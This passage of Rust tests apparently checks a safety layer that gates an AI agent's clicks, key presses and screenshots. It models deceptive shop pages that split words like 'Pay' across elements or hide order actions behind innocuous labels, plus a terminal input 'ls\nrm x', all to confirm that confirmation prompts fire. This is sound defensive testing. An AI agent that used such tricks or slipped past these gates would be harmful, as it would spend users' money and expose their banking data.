    assert_eq!(a.tries(key("w")), Did::Said(Outcome::Done));
    for keys in [&["w"][..], &["ctrl", "w"], &["shift", "e"]] {
        assert_eq!(a.tries(hold(keys, &[])), Did::Said(Outcome::Done));
    }
    for keys in [&["ctrl", "q"][..], &["Q", "Ctrl"], &["alt", "tab"]] {
        a.must_ask(hold(keys, &[]), "Hold \"");
    }
    for name in ["alt+f4", "super", "f12", "ctrl+q"] {
        a.must_ask(key(name), "Press the key");
    }
    a.must_ask(typed("gg"), "Type this?");
}

#[test]
fn what_only_looks_needs_no_question() {
    let Some(mut a) = Attack::shop(&[]) else {
        return;
    };
    let at = a.at();
    for control in [
        fake::button("Photos", AREA),
        fake::button("Next page", AREA),
        fake::button("Order history", AREA),
        fake::Control {
            value: "Photos",
            ..fake::button("Photos", AREA)
        },
        fake::link("Cedar Court £74", AREA, "https://shop.example/cedar"),
        fake::Control {
            role: 37,
            ..fake::button("Reviews", AREA)
        },
        fake::Control {
            role: 79,
            path: "/field",
            ..fake::button("Where to?", AREA)
        },
    ] {
        let name = control.name;
        a.app.browse(SHOP, &[control]);
        assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done), "{name}");
        assert_eq!(a.presses(), 1, "{name}");
    }
    let scroll = Step::Scroll { at, steps: 3 };
    assert_eq!(a.tries(scroll), Did::Said(Outcome::Done));
}

#[test]
fn next_and_cancel_always_ask() {
    let Some(mut a) = Attack::shop(&[]) else {
        return;
    };
    let at = a.at();
    for (label, text, asks) in [
        ("Next", "Photo 1 of 3", true),
        ("Next", "Total £45", true),
        ("Next", "Schritt 3: Bestellung prüfen", true),
        ("Cancel", "Your order arrives tomorrow", true),
        ("Cancel", "Choose a date", true),
        ("Close", "Total £45", false),
        ("Photos", "Total £45", false),
    ] {
        // Beside the button, not in it.
        let text = fake::Control {
            path: "/inner",
            ..fake::text(text, (30, 40, 200, 40))
        };
        let name = text.name;
        a.app.browse(SHOP, &[fake::button(label, AREA), text]);
        a.look();
        a.w.tell(&a.app);
        a.send(left(at), None);
        let did = a.did();
        if asks {
            let Did::Asked(q) = &did else {
                panic!("{label}, {name}: {did:?}");
            };
            assert!(q.contains("This can place or cancel an order."), "{q}");
            a.w.reply(false);
            assert_eq!(a.w.outcome(&mut a.h), Outcome::Declined);
            a.watch_again();
        } else {
            assert_eq!(did, Did::Said(Outcome::Done), "{label}, {name}");
        }
        assert_eq!(a.presses(), usize::from(!asks), "{label}, {name}");
    }
    a.app.browse(SHOP, &[fake::button("Next", AREA)]);
    a.must_ask(left(at), "This can place or cancel an order.");
}

// A page can cut a word into parts, or give a button a name that says less
// than what shows.
#[test]
fn words_in_parts_count_like_one_word() {
    let Some(mut a) = Attack::shop(&[]) else {
        return;
    };
    let at = a.at();
    let link = |name| fake::link(name, AREA, "https://shop.example/a");
    let show = |a: &Attack, top: fake::Control, texts: &[_], inner: &[_]| {
        let mut page = vec![top];
        page.extend(fake::parts(texts, inner));
        a.app.browse(SHOP, &page);
    };
    show(&a, link("Details"), &["See", "more", "photos"], &[]);
    assert_eq!(a.tries(left(at)), Did::Said(Outcome::Done));
    a.presses();
    let pay = "This can pay or order something.";
    for (name, texts, inner, asks) in [
        ("Details", &["P", "a", "y"][..], &[][..], pay),
        ("Details", &["De", "le", "te"], &[], "This can delete"),
        // The parts of a word are also in the words before it.
        ("Details", &["map", "p", "a", "y"], &[], pay),
        ("Details", &["to", "de", "le", "te"], &[], "This can delete"),
        ("a", &["P", "a", "y"], &[], pay),
        ("Details", &["Details", "Pay now"], &[], pay),
        // One part holds others.
        ("Details", &["", "y"], &["P", "a"], pay),
    ] {
        show(&a, link(name), texts, inner);
        a.must_ask(left(at), asks);
    }
    // Firefox tells the words between the parts only with a mark for each
    // part.
    let between = fake::Control {
        value: "P\u{fffc}y",
        ..link("Details")
    };
    show(&a, between, &["a"], &[]);
    a.must_ask(left(at), pay);
    // The name is longer than what shows.
    show(&a, fake::button("How to pay", AREA), &["Pay"], &[]);
    a.must_ask(left(at), "Press \"How to pay\", which shows \"Pay\"?");
    // What Core did not read can be anything.
    for texts in [
        vec!["photos"; 70],
        vec![Box::leak("zq ".repeat(90).into_boxed_str()); 5],
    ] {
        show(&a, link("Details"), &texts, &[]);
        a.must_ask(left(at), "Press \"Details\"");
    }
}

// Plain words are no control. The page around them can still wait for a
// click there.
#[test]
fn a_click_on_plain_words_asks() {
    let Some(mut a) = Attack::shop(&[]) else {
        return;
    };
    let at = a.at();
    let words = fake::Control {
        path: "/inner",
        ..fake::text("Photos", AREA)
    };
    a.app.browse(SHOP, &[words]);
    a.must_ask(left(at), "\"Photos\"");
}

/// A menu of this window, 300 x 200 around a place in it.
fn menu(a: &mut Attack, (x, y): (i32, i32)) -> (WlSurface, xdg_popup::XdgPopup) {
    let q = a.p.queue.handle();
    let shell = a.p.app.shell.as_ref().unwrap();
    let pos = shell.create_positioner(&q, ());
    pos.set_size(300, 200);
    pos.set_anchor_rect(x, y, 1, 1);
    let s = a.p.app.comp.as_ref().unwrap().create_surface(&q, ());
    let xdg = shell.get_xdg_surface(&s, &q, ());
    let popup = xdg.get_popup(Some(&a._keep.0), &pos, &q, ());
    s.commit();
    a.w.pump(&mut a.p);
    show_sized(&a.p, &s, (300, 200), &[0x40; 300 * 200 * 4]);
    a.w.pump(&mut a.p);
    (s, popup)
}

#[test]
fn nothing_is_pressed_in_a_menu_that_no_picture_shows() {
    let page = [fake::button("Photos", (0, 0, 500, 400))];
    let Some(mut a) = Attack::shop(&page) else {
        return;
    };
    let at = a.at();
    let picture = |a: &Attack, x: f32| {
        let s = a.w.session();
        let w = s.grants[&TaskId(1)].pictures.back().unwrap().windows[0].area;
        Point {
            x: w.x + w.w * x / 500.,
            y: at.y,
        }
    };
    let (inside, outside) = (picture(&a, 420.), picture(&a, 600.));
    assert_eq!(a.tries(left(inside)), Did::Said(Outcome::Done));
    assert_eq!(a.presses(), 1);
    // It opens while Core looks at the page.
    a.look();
    a.w.data.state.live.session.as_mut().unwrap().hand = None;
    a.send(left(inside), None);
    assert!(a.w.session().look.is_some());
    let _menu = menu(&mut a, (500, 200));
    assert_eq!(a.did(), Did::Said(Outcome::Stale));
    assert_eq!(a.presses(), 0);
    // Voice can't see it, and Core reads the page below it.
    a.must_ask(left(inside), "a place without a name");
    a.must_fail(left(outside));
    a.must_fail(Step::Drag {
        from: at,
        to: outside,
    });
    // It can also open after Core has looked, just before the click.
    a.look();
    let step = left(inside);
    let ToCore::Act { task, frame, .. } = act(0, &a.picture, step.clone()) else {
        unreachable!();
    };
    // A yes to a button on the page is none to what is in the menu.
    for (yes, does) in [
        ((false, false), Outcome::Stale),
        ((true, false), Outcome::Changed),
        ((true, true), Outcome::Done),
    ] {
        let core = &mut a.w.data.state;
        let mut s = core.live.session.take().unwrap();
        s.deliver(core, 99, task, frame, &step, yes).unwrap();
        core.live.session = Some(s);
        assert_eq!(a.did(), Did::Said(does));
    }
    // The menu got the click, not the window.
    a.look();
    a.send(left(inside), None);
    a.w.asked();
    a.w.reply(true);
    assert_eq!(a.w.outcome(&mut a.h), Outcome::Done);
}

#[test]
fn a_menu_that_opens_during_a_question_gets_no_click() {
    let page = [fake::button("Make public", (0, 0, 500, 400))];
    let Some(mut a) = Attack::shop(&page) else {
        return;
    };
    let at = a.at();
    a.look();
    a.send(left(at), None);
    a.w.asked();
    let _menu = menu(&mut a, (250, 200));
    a.w.reply(true);
    let did = a.w.outcome(&mut a.h);
    assert!(matches!(did, Outcome::Changed | Outcome::Stale), "{did:?}");
    assert_eq!(a.presses(), 0);
}

#[test]
fn a_terminal_with_another_name_asks_like_a_terminal() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let window = a.window().to_string();
    assert_eq!(a.tries(key("Down")), Did::Said(Outcome::Done));
    let sites = &mut a.w.data.state.live.sites;
    sites.learn_shell(&window, Some(true));
    a.must_ask(key("Down"), "Press Down in the terminal?");
    a.must_ask(left(a.at()), "Click in the terminal?");
    // A line of its own would run.
    a.must_ask(
        typed("ls\nrm x"),
        "Type this in the terminal?\n\n\"ls\\nrm x\"",
    );
    a.w.data.state.copy_to_clipboard("ls ~".into());
    a.must_ask(key("ctrl+shift+v"), "ls ~");
}

#[test]
fn a_click_does_not_land_once_the_hand_is_back() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let at = a.at();
    for moves in [false, true] {
        a.look();
        a.w.data.state.live.session.as_mut().unwrap().hand = None;
        a.send(left(at), None);
        // Core still looks at the page.
        assert!(a.w.session().look.is_some());
        if moves {
            a.w.data.state.live_pointer_distance(5.);
        }
        let wanted = if moves { Outcome::Stale } else { Outcome::Done };
        assert_eq!(a.did(), Did::Said(wanted));
        assert_eq!(a.presses(), usize::from(!moves));
    }
}

const KLARNA: &str = "https://www.klarna.com/pay";
const AD: &str = "https://ads.example/banner";

impl Attack {
    /// The same, with the time of each picture from now on.
    fn stream_times(&mut self, ms: u64) -> Vec<Duration> {
        let start = Instant::now();
        let end = start + Duration::from_millis(ms);
        let mut times = vec![];
        while Instant::now() < end && self.w.question().is_none() {
            self.n += 1;
            paint(&self.p, &self.s, busy_page(self.n as i32, "12"));
            self.w.pump(&mut self.p);
            self.w.data.state.live.metadata_changed();
            for _ in 0..20 {
                self.w.turn();
                while let Some(msg) = self.h.next() {
                    if matches!(msg, ToHelper::Frame { windows, .. } if !windows.is_empty()) {
                        times.push(start.elapsed());
                    }
                }
                std::thread::sleep(Duration::from_millis(1));
            }
        }
        times
    }

    /// The page changes all the time. Count the pictures that show it, until
    /// Core asks something.
    fn stream(&mut self, ms: u64) -> usize {
        self.pictures(ms, false)
    }

    /// The same, and count on while a question is open if `asked`.
    fn pictures(&mut self, ms: u64, asked: bool) -> usize {
        let end = Instant::now() + Duration::from_millis(ms);
        let mut sent = 0;
        while Instant::now() < end && (asked || self.w.question().is_none()) {
            self.n += 1;
            paint(&self.p, &self.s, busy_page(self.n as i32, "12"));
            self.w.pump(&mut self.p);
            self.w.data.state.live.metadata_changed();
            for _ in 0..60 {
                self.w.turn();
                while let Some(msg) = self.h.next() {
                    sent += usize::from(
                        matches!(msg, ToHelper::Frame { windows, .. } if !windows.is_empty()),
                    );
                }
                std::thread::sleep(Duration::from_millis(1));
            }
        }
        sent
    }
}

#[test]
fn a_closed_page_in_a_frame_closes_the_window() {
    let page = [fake::button("Photos", AREA)];
    for lists in [true, false] {
        let Some(mut a) = Attack::shop(&page) else {
            return;
        };
        for open in [
            &[Some(AD)][..],
            &[Some(AD), Some(SHOP)],
            &[Some("about:srcdoc")],
        ] {
            a.app.frames(open, lists);
            // A busy computer takes longer.
            let shown = (0..4).any(|_| a.stream(700) > 1);
            assert!(shown, "{open:?} {lists}");
            assert_eq!(a.w.question(), None, "{open:?} {lists}");
        }
        for closed in [&[Some(KLARNA)][..], &[Some(AD), Some(KLARNA)]] {
            let mut a = Attack::shop(&page).unwrap();
            // It loads while Voice watches.
            a.app.frames(closed, lists);
            assert_eq!(a.stream(1200), 0, "{closed:?} {lists}");
            assert_eq!(a.w.question(), None, "{closed:?} {lists}");
        }
        for url in [Some("gopher://x.example"), None] {
            let mut a = Attack::shop(&page).unwrap();
            a.app.frames(&[Some(AD), url], lists);
            // Without lists Core sees an empty frame as a part of the page.
            if url.is_some() || lists {
                assert_eq!(a.stream(5000), 0, "{url:?} {lists}");
                let q = a.w.question().unwrap_or_default();
                assert!(!q.is_empty(), "{url:?} {lists}");
                assert!(q.contains("can't read all of what this page shows"), "{q}");
            }
        }
    }
}

#[test]
fn a_field_for_a_bank_card_stops_the_pictures() {
    let field = |name| fake::Control {
        path: "/entry",
        name,
        ..fake::field(79, AREA)
    };
    // Some apps have no list of the fields.
    for (name, open, lists) in [
        ("City", true, false),
        ("Card number", false, false),
        ("City", true, true),
        ("Promo code", true, true),
        ("Card number", false, true),
        ("MM / YY", false, true),
        ("1234 1234 1234 1234", false, true),
        ("IBAN", false, true),
        ("Einmalcode", false, true),
    ] {
        let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
            return;
        };
        a.app.browse(SHOP, &[field(name)]);
        a.app.frames(&[], lists);
        assert_eq!(a.stream(700) > 0, open, "{name} {lists}");
        assert_eq!(a.w.question(), None, "{name}");
    }
}

#[test]
fn an_app_that_shows_a_web_page_later_is_found() {
    let app_id = "org.example.MyShop";
    let Some((mut w, mut p, s, mut h, app, _keep)) = window_of("MyShop", app_id) else {
        return;
    };
    app.show(&[fake::button("Photos", AREA)]);
    paint(&p, &s, busy_page(0, "12"));
    w.pump(&mut p);
    w.handle(watch(1), false);
    w.asked();
    w.reply(true);
    yes_to_the_window(&mut w);
    let picture = w.look(&mut p, &mut h);
    let mut a = Attack {
        w,
        p,
        s,
        h,
        app,
        _keep,
        n: 0,
        picture,
    };
    assert!(a.stream(800) > 1);
    a.app.browse("https://www.paypal.com/myaccount", &[]);
    // The pictures until Core looks again. A busy computer takes longer.
    assert!((0..12).any(|_| a.stream(400) == 0));
    assert_eq!(a.stream(1500), 0);
    assert_eq!(a.w.question(), None);
}

#[test]
fn a_long_label_never_holds_up_core() {
    let Some(mut a) = Attack::shop(&[]) else {
        return;
    };
    let at = a.at();
    let long = || -> &'static str { Box::leak("zq ".repeat(10_000).into_boxed_str()) };
    a.app.browse(
        SHOP,
        &[fake::button(long(), AREA), fake::text(long(), AREA)],
    );
    a.look();
    a.w.tell(&a.app);
    a.send(left(at), None);
    let mut worst = Duration::ZERO;
    let end = Instant::now() + Duration::from_secs(6);
    while a.w.question().is_none() && Instant::now() < end {
        let t = Instant::now();
        a.w.turn();
        worst = worst.max(t.elapsed());
        std::thread::sleep(Duration::from_micros(300));
    }
    assert!(a.w.question().is_some());
    eprintln!("the longest turn of Core {worst:?}");
    // A debug build takes about 12 times as long.
    let limit = if cfg!(debug_assertions) { 200 } else { 30 };
    assert!(worst < Duration::from_millis(limit), "{worst:?}");
    a.w.reply(false);
    a.w.outcome(&mut a.h);
    a.watch_again();
    // A word at the end counts too: Core does not know what it did not read.
    let photos =
        || -> &'static str { Box::leak(format!("photos{}pay", " ".repeat(400)).into_boxed_str()) };
    a.app.browse(SHOP, &[fake::button(photos(), AREA)]);
    a.must_ask(left(at), "\"photos\"");
}

// A popup of an allowed window, such as that of a browser extension with
// passwords, never shows in a picture.
#[test]
fn a_popup_never_shows_in_a_picture() {
    let Some(mut a) = Attack::shop(&[]) else {
        return;
    };
    let q = a.p.queue.handle();
    let wm = a.p.app.shell.as_ref().unwrap();
    let pos = wm.create_positioner(&q, ());
    pos.set_size(200, 150);
    pos.set_anchor_rect(0, 0, 200, 150);
    let s = a.p.app.comp.as_ref().unwrap().create_surface(&q, ());
    let x = wm.get_xdg_surface(&s, &q, ());
    let _popup = x.get_popup(Some(&a._keep.0), &pos, &q, ());
    s.commit();
    a.w.pump(&mut a.p);
    let magenta: Vec<u8> = (0..200 * 150)
        .flat_map(|_| 0x00ff00ffu32.to_le_bytes())
        .collect();
    show_sized(&a.p, &s, (200, 150), &magenta);
    a.look();
    let window = a.w.data.state.focused_window().unwrap();
    let popups =
        smithay::desktop::PopupManager::popups_for_surface(window.toplevel().unwrap().wl_surface());
    assert_eq!(popups.count(), 1, "the popup is on the screen");
    let session = a.w.data.state.live.session.as_ref().unwrap();
    let picture = session.grants[&TaskId(1)].pictures.back().unwrap();
    let mut file = session.references.get(picture.capture).unwrap();
    let mut bytes = vec![];
    std::io::Read::read_to_end(&mut file, &mut bytes).unwrap();
    assert!(bytes.len() > 1000);
    let pink = bytes
        .chunks_exact(4)
        .filter(|p| p[0] > 200 && p[1] < 60 && p[2] > 200)
        .count();
    assert_eq!(pink, 0, "the popup was in the picture");
}

// An app that is no browser and shows no page Core can read can still have
// a web view, for example with a bank in it. The question about the screen
// names it. Only a few known apps don't ask.
#[test]
fn an_app_with_a_page_that_core_cannot_read_asks() {
    for (app_id, asks) in [("org.example.Notes", true), ("org.gnome.Nautilus", false)] {
        let Some((mut w, mut p, s, mut h, app, _keep)) = window_of("Notes", app_id) else {
            return;
        };
        app.show(&[fake::text("Kontostand 12.345,67 EUR", AREA)]);
        paint(&p, &s, busy_page(0, "12"));
        w.pump(&mut p);
        w.handle(watch(1), false);
        // The screen question names it, and a yes to the screen is no yes to it.
        let screen = w.asked();
        assert_eq!(screen.contains("Notes"), asks, "{app_id}: {screen}");
        assert!(
            !screen.contains("can't read what this app shows"),
            "{screen}"
        );
        w.reply(true);
        let mut sent = 0;
        let mut question = None;
        let end = Instant::now() + Duration::from_millis(2000);
        while Instant::now() < end && question.is_none() {
            w.turn();
            while let Some(msg) = h.next() {
                sent += usize::from(
                    matches!(msg, ToHelper::Frame { windows, .. } if !windows.is_empty()),
                );
            }
            question = w.question().map(str::to_owned);
            std::thread::sleep(Duration::from_millis(2));
        }
        assert_eq!(
            question
                .as_deref()
                .is_some_and(|q| q.contains("can't read what this app shows")),
            asks,
            "{app_id}: {question:?}"
        );
        if asks {
            assert_eq!(sent, 0, "{app_id}");
            w.reply(false);
            let end = Instant::now() + Duration::from_millis(800);
            while Instant::now() < end {
                w.turn();
                while let Some(msg) = h.next() {
                    sent += usize::from(
                        matches!(msg, ToHelper::Frame { windows, .. } if !windows.is_empty()),
                    );
                }
                std::thread::sleep(Duration::from_millis(2));
            }
        }
        assert_eq!(sent > 0, !asks, "{app_id}");
    }
}

// More fields than Core reads, codes in fields without a name, and bank numbers.
#[test]
fn what_a_field_holds_counts_too() {
    let field = |path, name, value| fake::Control {
        path,
        name,
        value,
        ..fake::field(79, AREA)
    };
    let more = fake::more;
    let cases: [(&str, Vec<fake::Control>, bool); 7] = [
        (
            "a code without a name",
            vec![field("/field", "", "481516")],
            false,
        ),
        (
            "six boxes for one digit each",
            ["4", "8", "1", "5", "1", "6"]
                .iter()
                .enumerate()
                .map(|(i, d)| field(more(i), "", d))
                .collect(),
            false,
        ),
        (
            "a card number in a field without a word for it",
            vec![field("/field", "Number", "4242 4242 4242 4242")],
            false,
        ),
        (
            "an account",
            vec![field("/field", "Account number", "00112233")],
            false,
        ),
        (
            "a phone number and the guests",
            vec![
                field("/field", "Phone", "+49 170 1234567"),
                field(more(0), "Adults", "2"),
                field(more(1), "Children", "1"),
                field(more(2), "Rooms", "1"),
                field(more(3), "Nights", "3"),
            ],
            true,
        ),
        ("a city", vec![field("/field", "City", "Leeds")], true),
        (
            "a long form",
            (0..60).map(|i| field(more(i), "Street", "")).collect(),
            true,
        ),
    ];
    for (what, fields, open) in cases {
        let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
            return;
        };
        a.app.browse(SHOP, &fields);
        a.app.frames(&[], true);
        assert_eq!(a.stream(700) > 0, open, "{what}");
        assert_eq!(a.w.question(), None, "{what}");
    }
    // More fields than Core reads: the page can't be read.
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    let mut fields: Vec<_> = (0..119).map(|i| field(more(i), "Street", "")).collect();
    fields.push(field("/field", "Card number", "4242 4242 4242 4242"));
    a.app.browse(SHOP, &fields);
    a.app.frames(&[], true);
    let t = Instant::now();
    let sent = a.stream(4000);
    let question = a.w.question().unwrap_or_default().to_owned();
    eprintln!(
        "a long form: {sent} pictures, question after {:?}",
        t.elapsed()
    );
    assert!(question.contains("can't read"), "{question}");
}

// In Chromium, an extension popup is part of the window's own surfaces, and
// shows to AT-SPI as a dialog beside the window.
#[test]
fn a_popup_that_chromium_draws_into_its_window_counts() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(700) > 0);
    a.app.bubble(Some("chrome-extension://abc/popup.html"));
    a.stream(400);
    assert_eq!(a.pictures(1500, true), 0, "a picture with the popup");
    assert_eq!(a.w.question(), None);
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    a.app.bubble(None);
    a.stream(8000);
    let question = a.w.question().unwrap_or_default().to_owned();
    assert!(question.contains("can't read"), "{question}");
}

// Chromium's preview of another tab is a tooltip without a page that calls
// itself hidden. No picture leaves while it is there, and it asks nothing,
// because it comes and goes all the time.
#[test]
fn the_preview_of_another_tab_holds_the_pictures() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(700) > 0);
    // The pill says why no picture comes.
    let preview = |a: &Attack| a.w.data.state.live.session.as_ref().unwrap().preview;
    assert!(!preview(&a));
    a.app.hover(true);
    a.stream(600);
    assert_eq!(a.pictures(2000, true), 0, "a picture with the preview");
    assert_eq!(a.w.question(), None);
    let late = Instant::now() + Duration::from_secs(8);
    while !preview(&a) && Instant::now() < late {
        assert_eq!(a.pictures(200, true), 0, "a picture with the preview");
    }
    assert!(preview(&a), "the pill gives no reason");
    a.app.hover(false);
    assert!(a.stream(3000) > 0, "no pictures after the preview went");
    assert_eq!(a.w.question(), None);
    assert!(!preview(&a));
}

// A page on an open site shows a frame of a closed one for two frames at a
// time. Firefox's tree shows it too briefly for a look, but Firefox tells
// about the frame it added.
#[test]
fn a_frame_that_shows_for_a_moment_closes_the_window() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    a.app.flash(KLARNA);
    a.stream(300);
    assert_eq!(a.pictures(2000, true), 0, "a picture after the flash");
    assert_eq!(a.w.question(), None);
    // The pause button does not open the window again. After a stop and a new
    // yes, a new task may look.
    a.w.data.state.live_control(TaskId(1), Control::Pause);
    a.w.data.state.live_control(TaskId(1), Control::Resume);
    assert_eq!(a.pictures(1000, true), 0, "a picture after a pause");
    // Nor does the same task at another place, and back.
    let mut other = watch(1);
    if let ToCore::Watch { place, .. } = &mut other {
        *place = Place::Window { window: a.window() };
    }
    a.w.handle(other, false);
    a.watch_again();
    assert_eq!(a.pictures(1000, true), 0, "a picture after another place");
    a.w.data.state.live_control(TaskId(1), Control::Stop);
    a.watch_again();
    a.w.asked();
    a.w.reply(true);
    assert!(a.stream(2000) > 0, "no picture for a new task");
    // A frame of an open site changes nothing.
    let Some(mut b) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    b.app.frames(&[], true);
    assert!(b.stream(1000) > 0);
    b.app.flash(AD);
    assert!(b.stream(2000) > 0, "no picture after an open frame");
}

// A page that loads gives its window another title. No look at a picture with
// the old one can find the page, so Core takes a new picture and asks nothing.
#[test]
fn a_page_that_loads_gives_a_new_picture() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    // The app says it first.
    a.app.rename("Basket");
    a.stream(400);
    a._keep.1.set_title("Basket".into());
    assert!(a.stream(900) > 0, "no picture with the new title");
    assert_eq!(a.w.question(), None);
}

// A tab can show for a moment, and then the one before it again. A picture from
// right after that has the old title and can still have the pixels of the other
// tab, so the old address does not count for it.
#[test]
fn a_title_that_comes_back_is_read_again() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    // The app never says which page this is.
    a._keep.1.set_title("Bank".into());
    a.stream(300);
    let waiting = |a: &Attack| {
        let s = a.w.session();
        let w = s
            .waiting
            .front()
            .map(|w| w.picture.windows[0].title.clone());
        (s.look.is_some(), w)
    };
    assert_eq!(waiting(&a), (true, Some("Bank".into())));
    a._keep.1.set_title("Page".into());
    a.w.pump(&mut a.p);
    let back = crate::voice::monotonic_ns().unwrap();
    assert!(a.stream(900) > 0, "no picture after the title came back");
    assert_eq!(a.w.question(), None);
    let window = look::key(&a.picture.2, a.window());
    let sites = &a.w.data.state.live.sites;
    assert!(sites.moved(&window, back), "the address from before counts");
    let pictures = &a.w.session().grants[&a.picture.0].pictures;
    let mut after = pictures.iter().filter(|p| p.taken > back);
    assert!(after.all(|p| !sites.moved(&window, p.taken)));
}

// On a hidden screen a newer picture tells about the title.
#[test]
fn a_newer_picture_of_a_hidden_screen_has_the_title() {
    let mut w = World::new();
    let mut h = w.live();
    let run = "1".repeat(32);
    let place = Place::Hidden { run: run.clone() };
    w.data.state.shared.agents.test_live_run(&run, 1);
    let mut watch = watch(1);
    if let ToCore::Watch { place: p, .. } = &mut watch {
        *p = place.clone();
    }
    w.handle(watch, true);
    assert_eq!(result(&mut h), Outcome::Done);
    let core = &mut w.data.state;
    let mut s = core.live.session.take().unwrap();
    let mut next = |core: &mut WorkspaceCore| {
        core.shared.agents.test_live_picture(&run);
        s.hidden_frames(core, &mut Instant::now()).unwrap();
        s.waiting.pop_back().unwrap()
    };
    let (old, mut new) = (next(core), next(core));
    new.picture.windows[0].title = "Basket".into();
    s.waiting = VecDeque::from([old, new]);
    s.check_waiting(core).unwrap();
    core.shared.agents.clear_test_runs();
    let pictures = &s.grants[&TaskId(1)].pictures;
    let titles: Vec<_> = pictures.iter().map(|p| &p.windows[0].title).collect();
    assert_eq!(titles, ["Basket"]);
}

// A browser has no address while a page loads, and its window is called
// something else for a moment.
#[test]
fn a_look_waits_for_a_page_that_loads() {
    let app = fake::App::start((500, 400));
    app.show(&[fake::button("Photos", AREA)]);
    let wanted = controls::bus::page::Wanted {
        pid: std::process::id(),
        title: "Page".into(),
        address: true,
        browser: true,
        patience: 2500,
        ..Default::default()
    };
    let page = std::thread::scope(|s| {
        let look = s.spawn(|| controls::bus::page::look(&app.socket, &wanted, || false));
        std::thread::sleep(Duration::from_millis(200));
        app.rename("Basket");
        std::thread::sleep(Duration::from_millis(300));
        app.browse(SHOP, &[]);
        look.join().unwrap()
    });
    assert_eq!(page.urls, Some(vec![SHOP.into()]));
}

impl Attack {
    /// The last picture, as one that still has to go out.
    fn waiting(&self) -> eyes::Waiting {
        let pictures = &self.w.session().grants[&TaskId(1)].pictures;
        eyes::Waiting {
            tasks: vec![TaskId(1)],
            picture: pictures.back().unwrap().clone(),
            at_ns: crate::voice::monotonic_ns().unwrap(),
            fd: std::fs::File::open("/dev/null").unwrap().into(),
        }
    }
}

// Core takes the grant away when a picture of a closed site waits to go out,
// or after half an hour. The screen still has its yes, so the task can come
// back without a question. The window stays closed for it.
#[test]
fn a_closed_window_stays_closed_when_core_ends_the_grant() {
    let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
        return;
    };
    a.app.frames(&[], true);
    assert!(a.stream(1000) > 0);
    let window = a.window().to_string();
    let picture = a.waiting();
    a.w.data.state.live.sites.close(&window);
    let s = a.w.data.state.live.session.as_mut().unwrap();
    s.look = None;
    s.waiting = VecDeque::from([picture]);
    a.w.turn();
    assert!(a.w.session().grants.is_empty());
    a.watch_again();
    assert_eq!(a.pictures(1000, true), 0, "a picture after the refusal");
    assert_eq!(a.w.question(), None);
    let s = a.w.data.state.live.session.as_mut().unwrap();
    s.grants.get_mut(&TaskId(1)).unwrap().until = Instant::now();
    a.w.turn();
    assert!(a.w.session().grants.is_empty());
    a.watch_again();
    assert_eq!(
        a.pictures(1000, true),
        0,
        "a picture after the end of the time"
    );
    assert_eq!(a.w.question(), None);
    // The last look saw the closed site in a frame that is gone by now.
    let shown = vec![
        sites::Site::Host("shop.example".into()),
        sites::Site::Frame("www.klarna.com".into()),
    ];
    let now = crate::voice::monotonic_ns().unwrap();
    let sites = &mut a.w.data.state.live.sites;
    sites.learn(&window, "Page", Some(shown), now);
    a.w.data.state.live_control(TaskId(1), Control::Stop);
    a.watch_again();
    a.w.asked();
    a.w.reply(true);
    assert!(a.stream(2000) > 0, "no picture for a new task");
}

// Voice says itself when a task is over. That gives it no closed window back,
// because the next task asks for the screen again.
#[test]
fn a_task_that_voice_ends_gives_no_closed_window_back() {
    use voice_protocol::live::{Status, TaskLine, TaskState};
    for state in [TaskState::Done, TaskState::Stopped, TaskState::Failed] {
        let Some(mut a) = Attack::shop(&[fake::button("Photos", AREA)]) else {
            return;
        };
        a.app.frames(&[], true);
        assert!(a.stream(1000) > 0);
        let over = |a: &mut Attack| {
            let line = TaskLine {
                task: TaskId(1),
                title: "A task".into(),
                state,
                place: None,
            };
            let status = Status {
                heard: String::new(),
                read: 0,
                tasks: vec![line],
            };
            a.w.handle(ToCore::Status(status), false);
            assert!(a.w.session().grants.is_empty(), "{state:?}");
        };
        over(&mut a);
        a.watch_again();
        assert!(a.stream(1000) > 0, "{state:?}: {:?}", a.w.question());
        let window = a.window().to_string();
        a.w.data.state.live.sites.close(&window);
        over(&mut a);
        a.watch_again();
        a.w.asked();
        assert_eq!(a.w.frames(&mut a.h, 500), 0, "{state:?}");
    }
}

// Pictures wait for a listener that is still starting, too.
#[test]
fn a_listener_counts_as_behind_until_it_listens() {
    use controls::bus::page::Heard;
    let (go, wait) = std::sync::mpsc::channel::<()>();
    let socket = Box::new(move || {
        let _ = wait.recv();
        None
    });
    let (over, ended) = std::sync::mpsc::channel();
    let found = move |heard| over.send(heard).is_ok();
    let stop = controls::bus::page::watch(socket, std::process::id(), found).unwrap();
    // Also before a listener could be 250 ms late.
    assert!(stop.behind() > Duration::from_secs(1));
    drop(go);
    assert_eq!(ended.recv(), Ok(Heard::Unsure));
    assert_eq!(ended.recv(), Ok(Heard::Gone));
    assert_eq!(stop.behind(), Duration::ZERO);
}

#[test]
fn a_listener_that_hears_nothing_is_unsure() {
    use controls::bus::page::Heard;
    for (refused, shouts) in [(false, false), (true, false), (false, true)] {
        let app = fake::App::start((500, 400));
        if refused {
            app.drop_registry();
        }
        let socket = app.socket.clone();
        let (tell, heard) = std::sync::mpsc::channel();
        let found = move |heard| tell.send(heard).is_ok();
        let socket = Box::new(move || Some(socket));
